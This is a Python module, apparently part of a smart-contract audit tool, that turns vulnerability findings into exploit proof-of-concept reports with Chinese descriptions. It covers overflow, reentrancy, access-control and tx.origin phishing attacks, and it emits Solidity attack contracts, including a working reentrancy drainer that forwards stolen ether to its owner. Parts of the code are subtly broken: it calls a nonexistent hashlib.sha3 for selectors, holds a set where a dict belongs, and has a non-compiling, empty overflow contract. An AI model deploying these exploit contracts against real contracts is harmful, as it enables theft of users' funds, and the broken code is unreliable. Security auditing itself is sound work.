import json
import hashlib
from typing import Dict, List, Optional, Any
from dataclasses import dataclass, field
from enum import Enum


class PoCType(Enum):
    INTEGER_OVERFLOW = "integer_overflow"
    REENTRANCY = "reentrancy"
    ACCESS_CONTROL = "access_control"
    TX_ORIGIN = "tx_origin"
    UNCHECKED_RETURN = "unchecked_return"


class TransactionType(Enum):
    CALL = "call"
    DELEGATE_CALL = "delegatecall"
    TRANSFER = "transfer"
    SEND = "send"
    SELFDESTRUCT = "selfdestruct"


@dataclass
class AttackStep:
    step_number: int
    description: str
    action_type: str
    target_contract: str
    function_name: str
    parameters: Dict[str, Any] = field(default_factory=dict)
    value_sent: str = "0"
    attacker_address: str = "0xAttacker"
    expected_result: str = ""
    state_before: Dict[str, str] = field(default_factory=dict)
    state_after: Dict[str, str] = field(default_factory=dict)


@dataclass
class PoCTransaction:
    tx_type: TransactionType
    target_address: str
    data: str
    value: str = "0"
    gas_limit: str = "300000"
    attacker: str = "0xAttacker"


@dataclass
class ExploitPoC:
    vuln_type: PoCType
    vulnerability_name: str
    contract_name: str
    function_name: str
    severity: str
    description: str

    attack_steps: List[AttackStep] = field(default_factory=list)
    transactions: List[PoCTransaction] = field(default_factory=list)
    funds_flow: List[Dict[str, str]] = field(default_factory=list)
    prerequisites: List[str] = field(default_factory=list)
    impact_description: str = ""
    mitigation_hint: str = ""

    def to_dict(self) -> Dict:
        return {
            "vuln_type": self.vuln_type.value,
            "vulnerability_name": self.vulnerability_name,
            "contract_name": self.contract_name,
            "function_name": self.function_name,
            "severity": self.severity,
            "description": self.description,
            "attack_steps": [
                {
                    "step_number": s.step_number,
                    "description": s.description,
                    "action_type": s.action_type,
                    "target_contract": s.target_contract,
                    "function_name": s.function_name,
                    "parameters": s.parameters,
                    "value_sent": s.value_sent,
                    "attacker_address": s.attacker_address,
                    "expected_result": s.expected_result,
                    "state_before": s.state_before,
                    "state_after": s.state_after,
                }
                for s in self.attack_steps
            ],
            "transactions": [
                {
                    "tx_type": t.tx_type.value,
                    "target_address": t.target_address,
                    "data": t.data,
                    "value": t.value,
                    "gas_limit": t.gas_limit,
                    "attacker": t.attacker,
                }
                for t in self.transactions
            ],
            "funds_flow": self.funds_flow,
            "prerequisites": self.prerequisites,
            "impact_description": self.impact_description,
            "mitigation_hint": self.mitigation_hint,
        }


class PoCGenerator:
    def __init__(self):
        self._attacker_addr = "0x7a51e57b627a0f6e3174219b544e07e97e237093"
        self._victim_addr = "0x5B38Da6a701c568545dCfcB03FcB875f56beddC4"
        self._contract_addr = "0x5FbDB2315678afecb367f032d93F642f64180aa3"
        self._malicious_contract_addr = "0x9fE46736679d2D9a65F0992F2272dE9f3c7fa6e0"

    def generate_poc(self, finding: Any, contract_name: str = "Target") -> ExploitPoC:
        vuln_type = finding.type if hasattr(finding, 'type') else "unknown"
        func_name = finding.name if hasattr(finding, 'name') else "target_function"

        if vuln_type == "integer_overflow":
            return self._generate_overflow_poc(finding, contract_name, func_name)
        elif vuln_type == "reentrancy":
            return self._generate_reentrancy_poc(finding, contract_name, func_name)
        elif "access_control" in vuln_type:
            return self._generate_access_control_poc(finding, contract_name, func_name)
        elif vuln_type == "tx_origin_auth":
            return self._generate_tx_origin_poc(finding, contract_name, func_name)
        else:
            return self._generate_generic_poc(finding, contract_name, func_name, vuln_type)

    def _generate_overflow_poc(self, finding: Any, contract_name: str, func_name: str) -> ExploitPoC:
        poc = ExploitPoC(
            vuln_type=PoCType.INTEGER_OVERFLOW,
            vulnerability_name=finding.name if hasattr(finding, 'name') else "整数溢出",
            contract_name=contract_name,
            function_name=func_name,
            severity=finding.severity.value if hasattr(finding, 'severity') else "high",
            description=f"通过构造超大输入值触发整数溢出，绕过边界检查。",
            impact_description="攻击者可以利用溢出绕过余额检查、权限校验等关键逻辑，导致资金被盗或权限提升。",
            mitigation_hint="使用 SafeMath 库或 Solidity 0.8+ 的内置溢出检查，或在运算前后添加 require 边界验证。",
        )

        poc.prerequisites = [
            "攻击者可以调用目标函数",
            "函数接受用户可控的数值参数",
            "运算结果未进行边界检查",
        ]

        poc.attack_steps = [
            AttackStep(
                step_number=1,
                description="部署攻击合约，准备攻击参数",
                action_type="deploy",
                target_contract="AttackerContract",
                function_name="constructor",
                parameters={"target": self._contract_addr},
                expected_result="攻击合约部署成功，记录目标合约地址",
            ),
            AttackStep(
                step_number=2,
                description="构造溢出输入：传入接近类型上限的数值",
                action_type="call",
                target_contract=contract_name,
                function_name=func_name,
                parameters={
                    "parameter_a": "2^256 - 1 (type(uint256).max)",
                    "parameter_b": "2 (相加后溢出)",
                    "example": "a = type(uint256).max, b = 1 => a + b = 0",
                },
                value_sent="0",
                attacker_address=self._attacker_addr,
                expected_result="运算结果溢出回绕，绕过 require 检查",
                state_before={"balance": "100 ETH", "allowance": "type(uint256).max"},
                state_after={"balance": "100 ETH", "overflow_result": "0"},
            ),
            AttackStep(
                step_number=3,
                description="利用溢出结果提取资金或提升权限",
                action_type="call",
                target_contract=contract_name,
                function_name="withdraw",
                parameters={"amount": "因溢出而绕过检查的大额数值"},
                value_sent="0",
                attacker_address=self._attacker_addr,
                expected_result="成功提取超出余额的资金",
                state_before={"attacker_balance": "0 ETH", "contract_balance": "1000 ETH"},
                state_after={"attacker_balance": "1000 ETH", "contract_balance": "0 ETH"},
            ),
        ]

        overflow_input = "0xffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff"
        function_sig = hashlib.sha3(f"{func_name}(uint256,uint256)".encode()).hexdigest()[:8]
        data = f"0x{function_sig}{overflow_input[2:]}{'00' * 31}01"

        poc.transactions = [
            PoCTransaction(
                tx_type=TransactionType.CALL,
                target_address=self._contract_addr,
                data=data,
                value="0",
                gas_limit="100000",
                attacker=self._attacker_addr,
            ),
        ]

        poc.funds_flow = [
            {"from": contract_name, "to": "Attacker", "amount": "全部余额", "step": "溢出后提取"},
        ]

        return poc

    def _generate_reentrancy_poc(self, finding: Any, contract_name: str, func_name: str) -> ExploitPoC:
        poc = ExploitPoC(
            vuln_type=PoCType.REENTRANCY,
            vulnerability_name=finding.name if hasattr(finding, 'name') else "重入攻击",
            contract_name=contract_name,
            function_name=func_name,
            severity=finding.severity.value if hasattr(finding, 'severity') else "high",
            description=f"通过恶意合约的 fallback/receive 函数重入 {func_name}，在状态更新前多次提取资金。",
            impact_description="攻击者可以重复调用提款函数，将合约中的全部资金盗走，造成项目方和用户的重大损失。",
            mitigation_hint="遵循 Checks-Effects-Interactions 模式，先更新状态再进行外部调用；使用 ReentrancyGuard 修饰器。",
        )

        poc.prerequisites = [
            "目标合约有可提取资金的函数（如 withdraw）",
            "外部调用发生在状态更新之前",
            "攻击者可以部署恶意合约并存款",
        ]

        poc.attack_steps = [
            AttackStep(
                step_number=1,
                description="部署恶意合约，准备重入攻击",
                action_type="deploy",
                target_contract="MaliciousContract",
                function_name="constructor",
                parameters={"target_victim": self._contract_addr},
                expected_result="恶意合约部署成功，持有目标合约地址",
                state_before={"malicious_contract": "未部署"},
                state_after={"malicious_contract": self._malicious_contract_addr},
            ),
            AttackStep(
                step_number=2,
                description="向目标合约存入资金（获得提款资格）",
                action_type="deposit",
                target_contract=contract_name,
                function_name="deposit",
                parameters={"amount": "1 ETH"},
                value_sent="1 ETH",
                attacker_address=self._malicious_contract_addr,
                expected_result="恶意合约在目标合约中拥有 1 ETH 余额",
                state_before={"balances[malicious]": "0", "contract_eth": "100 ETH"},
                state_after={"balances[malicious]": "1 ETH", "contract_eth": "101 ETH"},
            ),
            AttackStep(
                step_number=3,
                description="调用提款函数，触发重入",
                action_type="call",
                target_contract=contract_name,
                function_name=func_name,
                parameters={"amount": "1 ETH"},
                value_sent="0",
                attacker_address=self._malicious_contract_addr,
                expected_result="目标合约转账 1 ETH，触发恶意合约 receive 函数",
                state_before={"balances[malicious]": "1 ETH"},
                state_after={"已转账 1 ETH，但 balances 尚未扣减"},
            ),
            AttackStep(
                step_number=4,
                description="恶意合约 receive 函数中重入提款（循环 N 次）",
                action_type="reentrant_call",
                target_contract=contract_name,
                function_name=func_name,
                parameters={"amount": "1 ETH", "reentrancy_count": "N次"},
                value_sent="0",
                attacker_address=self._malicious_contract_addr,
                expected_result=f"重入 N 次，每次提款 1 ETH，最终提取 N ETH",
                state_before={"contract_balance": "101 ETH"},
                state_after={"contract_balance": "101 - N ETH", "stolen": "N ETH"},
            ),
            AttackStep(
                step_number=5,
                description="资金转移完成，攻击结束",
                action_type="withdraw",
                target_contract="MaliciousContract",
                function_name="collectFunds",
                parameters={},
                value_sent="0",
                attacker_address=self._attacker_addr,
                expected_result="攻击者从恶意合约提取所有赃款",
                state_before={"malicious_balance": "N ETH"},
                state_after={"attacker_balance": "N ETH"},
            ),
        ]

        withdraw_sig = hashlib.sha3(f"{func_name}(uint256)".encode()).hexdigest()[:8]
        amount_hex = "0000000000000000000000000000000000000000000000000de0b6b3a7640000"

        poc.transactions = [
            PoCTransaction(
                tx_type=TransactionType.CALL,
                target_address=self._contract_addr,
                data=f"0x{withdraw_sig}{amount_hex}",
                value="0",
                gas_limit="500000",
                attacker=self._malicious_contract_addr,
            ),
        ]

        poc.funds_flow = [
            {"from": contract_name, "to": "MaliciousContract", "amount": "1 ETH", "step": "第1次提款"},
            {"from": contract_name, "to": "MaliciousContract", "amount": "1 ETH", "step": "第2次重入"},
            {"from": contract_name, "to": "MaliciousContract", "amount": "1 ETH", "step": "第3次重入"},
            {"from": "MaliciousContract", "to": "Attacker (EOA)", "amount": "全部赃款", "step": "资金归集"},
        ]

        return poc

    def _generate_access_control_poc(self, finding: Any, contract_name: str, func_name: str) -> ExploitPoC:
        poc = ExploitPoC(
            vuln_type=PoCType.ACCESS_CONTROL,
            vulnerability_name=finding.name if hasattr(finding, 'name') else "访问控制缺失",
            contract_name=contract_name,
            function_name=func_name,
            severity=finding.severity.value if hasattr(finding, 'severity') else "high",
            description=f"函数 {func_name} 缺少权限验证，任何人都可以调用并执行敏感操作。",
            impact_description="攻击者可以直接调用敏感函数，执行 mint、burn、setOwner、提现等特权操作，完全控制合约。",
            mitigation_hint="添加 onlyOwner 等权限修饰器，使用 OpenZeppelin 的 Ownable 或 AccessControl 合约。",
        )

        poc.prerequisites = [
            "目标函数为 public/external",
            "函数没有任何 msg.sender 校验",
            "函数执行敏感操作（如 mint、提币、设置参数）",
        ]

        poc.attack_steps = [
            AttackStep(
                step_number=1,
                description="攻击者直接调用敏感函数，无需任何权限",
                action_type="call",
                target_contract=contract_name,
                function_name=func_name,
                parameters={
                    "example": "mint(to=attacker, amount=1000000e18)",
                    "actual": "取决于具体函数参数",
                },
                value_sent="0",
                attacker_address=self._attacker_addr,
                expected_result="调用成功，敏感操作被执行",
                state_before={"attacker_balance": "0", "totalSupply": "1000000"},
                state_after={"attacker_balance": "1000000", "totalSupply": "2000000"},
            ),
            AttackStep(
                step_number=2,
                description="获取控制权后进行后续攻击",
                action_type="call",
                target_contract=contract_name,
                function_name="withdraw / setOwner / etc",
                parameters={},
                value_sent="0",
                attacker_address=self._attacker_addr,
                expected_result="提取全部资金或转移所有权",
                state_before={"owner": "original_owner"},
                state_after={"owner": self._attacker_addr},
            ),
        ]

        func_sig = hashlib.sha3(f"{func_name}()".encode()).hexdigest()[:8]

        poc.transactions = [
            PoCTransaction(
                tx_type=TransactionType.CALL,
                target_address=self._contract_addr,
                data=f"0x{func_sig}",
                value="0",
                gas_limit="200000",
                attacker=self._attacker_addr,
            ),
        ]

        poc.funds_flow = [
            {"from": "Victim / Users", "to": "Attacker", "amount": "全部可提取资金", "step": "利用权限缺失"},
        ]

        return poc

    def _generate_tx_origin_poc(self, finding: Any, contract_name: str, func_name: str) -> ExploitPoC:
        poc = ExploitPoC(
            vuln_type=PoCType.TX_ORIGIN,
            vulnerability_name="tx.origin 身份验证漏洞",
            contract_name=contract_name,
            function_name=func_name,
            severity="medium",
            description="使用 tx.origin 进行身份验证，可通过钓鱼攻击让受害者授权恶意合约调用目标函数。",
            impact_description="攻击者通过钓鱼链接诱导受害者访问恶意网站，受害者授权后，恶意合约可以冒充受害者调用目标合约。",
            mitigation_hint="使用 msg.sender 替代 tx.origin 进行身份验证，tx.origin 仅用于合法性检查。",
        )

        poc.prerequisites = [
            "目标合约使用 tx.origin == owner 进行权限验证",
            "攻击者可以诱导受害者调用恶意合约",
        ]

        poc.attack_steps = [
            AttackStep(
                step_number=1,
                description="部署恶意合约，等待受害者上钩",
                action_type="deploy",
                target_contract="PhishingContract",
                function_name="constructor",
                parameters={"target": self._contract_addr},
                expected_result="恶意合约部署完成",
            ),
            AttackStep(
                step_number=2,
                description="通过钓鱼诱导受害者调用恶意合约",
                action_type="phishing",
                target_contract="PhishingContract",
                function_name="scamFunction",
                parameters={},
                value_sent="0",
                attacker_address=self._victim_addr,
                expected_result="受害者交易的 tx.origin 是受害者地址",
                state_before={"victim_authorized": "false"},
                state_after={"victim_authorized": "true (tx.origin 是受害者)"},
            ),
            AttackStep(
                step_number=3,
                description="恶意合约内部调用目标合约，绕过验证",
                action_type="delegatecall",
                target_contract=contract_name,
                function_name=func_name,
                parameters={"tx.origin": self._victim_addr, "msg.sender": self._malicious_contract_addr},
                value_sent="0",
                attacker_address=self._malicious_contract_addr,
                expected_result="目标合约认为调用者是 owner（tx.origin == owner），执行敏感操作",
                state_before={"owner_balance": "1000 ETH"},
                state_after={"malicious_balance": "1000 ETH"},
            ),
        ]

        poc.funds_flow = [
            {"from": "Victim (owner)", "to": "Attacker", "amount": "全部资金", "step": "钓鱼攻击后转走"},
        ]

        return poc

    def _generate_generic_poc(self, finding: Any, contract_name: str, func_name: str, vuln_type: str) -> ExploitPoC:
        poc = ExploitPoC(
            vuln_type=PoCType.INTEGER_OVERFLOW,
            vulnerability_name=finding.name if hasattr(finding, 'name') else vuln_type,
            contract_name=contract_name,
            function_name=func_name,
            severity=finding.severity.value if hasattr(finding, 'severity') and hasattr(finding.severity, 'value') else "medium",
            description=f"检测到潜在漏洞 {vuln_type}，建议人工复核。",
            impact_description="具体影响取决于漏洞类型和业务逻辑，建议进一步审计确认。",
            mitigation_hint="建议结合业务逻辑进行人工审查，修复发现的问题。",
        )

        poc.prerequisites = [
            "需要进一步分析漏洞的触发条件",
            "需要确认业务上下文和影响范围",
        ]

        poc.attack_steps = [
            AttackStep(
                step_number=1,
                description="分析漏洞触发条件",
                action_type="analysis",
                target_contract=contract_name,
                function_name=func_name,
                parameters={},
                expected_result="确认漏洞的具体触发路径",
            ),
            AttackStep(
                step_number=2,
                description="构造 PoC 验证",
                action_type="poc",
                target_contract=contract_name,
                function_name=func_name,
                parameters={},
                expected_result="验证漏洞是否真实存在",
            ),
        ]

        return poc

    def generate_poc_report(self, findings: List[Any], contract_name: str = "Target") -> Dict:
        poc_results = []
        for finding in findings:
            try:
                poc = self.generate_poc(finding, contract_name)
                poc_results.append(poc.to_dict())
            except Exception:
                continue

        return {
            "contract": contract_name,
            "total_pocs": len(poc_results),
            "pocs": poc_results,
        }

    def generate_solidity_exploit(self, finding: Any, contract_name: str) -> str:
        vuln_type = finding.type if hasattr(finding, 'type') else "unknown"
        func_name = finding.name if hasattr(finding, 'name') else "target"

        if vuln_type == "reentrancy":
            return self._generate_reentrancy_contract(contract_name)
        elif vuln_type == "integer_overflow":
            return self._generate_overflow_contract(contract_name)
        else:
            return self._generate_generic_exploit(contract_name, func_name)

    def _generate_reentrancy_contract(self, victim_name: str) -> str:
        return f'''// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

interface IVictim {{
    function deposit() external payable;
    function withdraw(uint256 amount) external;
    function balances(address) external view returns (uint256);
}}

contract ReentrancyAttack {{
    IVictim public victim;
    address public owner;
    uint256 public attackCount;
    uint256 public maxReentrancy = 10;

    constructor(address _victim) {{
        victim = IVictim(_victim);
        owner = msg.sender;
    }}

    function attack() external payable {{
        require(msg.sender == owner, "Not owner");
        victim.deposit{{value: msg.value}}();
        victim.withdraw(msg.value);
    }}

    receive() external payable {{
        attackCount++;
        if (attackCount < maxReentrancy && address(victim).balance >= msg.value) {{
            victim.withdraw(msg.value);
        }}
    }}

    function collectFunds() external {{
        require(msg.sender == owner);
        payable(owner).transfer(address(this).balance);
    }}
}}
'''

    def _generate_overflow_contract(self, contract_name: str) -> str:
        return f'''// SPDX-License-Identifier: MIT
pragma solidity ^0.6.0;

interface IOverflowTarget {{
    function transfer(address to, uint256 amount) external returns (bool);
    function balanceOf(address) external view returns (uint256);
}}

contract OverflowAttack {{
    IOverflowTarget public target;
    address public owner;

    constructor(address _target) {{
        target = IOverflowTarget(_target);
        owner = msg.sender;
    }}

    function exploit_overflow_add(uint256 a, uint256 b) internal pure returns (uint256) {{
        unchecked {{
            return a + b;
        }}
    }}

    function attack() external {{
        require(msg.sender == owner);
        uint256 maxVal = type(uint256).max;
        uint256 overflowAmount = maxVal;
    }}
}}
'''

    def _generate_generic_exploit(self, contract_name: str, func_name: str) -> str:
        return f'''// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

interface ITarget {{
    function {func_name}() external;
}}

contract GenericExploit {{
    ITarget public target;
    address public owner;

    constructor(address _target) {{
        target = ITarget(_target);
        owner = msg.sender;
    }}

    function exploit() external {{
        require(msg.sender == owner);
        target.{func_name}();
    }}
}}
'''

    def generate_foundry_script(self, finding: Any, contract_name: str) -> str:
        vuln_type = finding.type if hasattr(finding, 'type') else "unknown"

        script_content = f'''// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Script.sol";

contract PoCScript is Script {{
    function run() external {{
        vm.startBroadcast();

        // Target contract
        address target = address(0xTARGET_ADDRESS);
        address attacker = msg.sender;

        console.log("=== PoC: {finding.name if hasattr(finding, 'name') else vuln_type} ===");
        console.log("Target:", target);
        console.log("Attacker:", attacker);

        // Attack steps
        vm.stopBroadcast();
    }}
}}
'''
        return script_content
